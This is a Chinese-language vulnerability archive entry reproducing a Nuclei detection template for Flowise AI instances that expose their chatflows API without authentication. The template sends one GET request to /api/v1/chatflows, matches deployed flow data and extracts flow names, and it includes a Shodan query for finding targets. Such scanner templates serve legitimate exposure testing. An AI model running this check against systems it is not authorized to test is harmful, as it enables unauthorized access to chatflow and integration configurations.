---
title: 'flowise-chatflows-exposure: Flowise AI - Unauthenticated Chatflows API Exposure'
cve: ''
severity: 高危
type: ''
vendor: flowiseai
product: flowise
published: '2026-09-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/flowise-chatflows-exposure.yaml
biupoc_url: https://poc.biu.life/ti/PHyJhXU8X27SSr0aYniOG69SGbiL1-7F2SSoslM07Vv3lKEbRwmNGfcwuIpzbv-L697o-QnxEBnAF6hzOhw7RwdYMAHSLu1v40mHREmbNRrrVsQ8ehY
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/flowise-chatflows-exposure.yaml
---

# flowise-chatflows-exposure: Flowise AI - Unauthenticated Chatflows API Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PHyJhXU8X27SSr0aYniOG69SGbiL1-7F2SSoslM07Vv3lKEbRwmNGfcwuIpzbv-L697o-QnxEBnAF6hzOhw7RwdYMAHSLu1v40mHREmbNRrrVsQ8ehY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：flowise
- **收录日期**：2026-09-17
- **PoC 状态**：Public

## 描述

Flowise AI instance is exposed without authentication, allowing unauthorized access to visual LLM chatflows and integration configurations.

## PoC

```yaml
id: flowise-chatflows-exposure

info:
  name: Flowise AI - Unauthenticated Chatflows API Exposure
  author: comradezephyr
  severity: high
  description: |
    Flowise AI instance is exposed without authentication, allowing unauthorized access to visual LLM chatflows and integration configurations.
  reference:
    - https://github.com/FlowiseAI/Flowise
    - https://docs.flowiseai.com/
  metadata:
    verified: true
    max-request: 1
    vendor: flowiseai
    product: flowise
    shodan-query: title:"Flowise"
  tags: flowise,flowiseai,exposure,unauth,mlops,ai,llm

http:
  - raw:
      - |
        GET /api/v1/chatflows HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "flowData") && contains(body, "\"deployed\"")'
          - 'status_code == 200'
        condition: and

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - '"name"\s*:\s*"([^"]+)"'
# digest: 4b0a00483046022100d2e549120a5c94bca84f95a796af74c7ccdf390dfc8faee55e057e944af861b9022100ed28818fde5e5c6334624d91b3a8346e721a7100bc040b1acb6eb709086c7d24:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_flowise-chatflows-exposure-flowise-ai-unauthenticated-chatflows-api-exposure.yaml`](../../pocs/2026/2026_flowise-chatflows-exposure-flowise-ai-unauthenticated-chatflows-api-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/apis/flowise-chatflows-exposure.yaml
